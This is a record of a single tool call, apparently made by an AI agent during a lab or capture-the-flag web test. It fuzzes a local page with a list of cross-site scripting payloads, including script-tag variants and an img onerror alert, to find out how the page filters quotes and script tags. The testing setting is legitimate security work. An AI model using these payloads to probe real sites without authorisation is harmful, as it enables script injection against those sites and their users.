# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1024,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32958/page","variables":{"p":["aaa('XSS')bbb","'XSS'","alert('XSS')","aaa\u003cscript\u003ebbb","aaa\u003cscript \u003ebbb\u003c/script \u003eccc","\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e","aaa\u003cscript x\u003ebbb\u003c/script x\u003eccc"]}},"identifier":"disambiguate_quote_and_script_filter"}
```

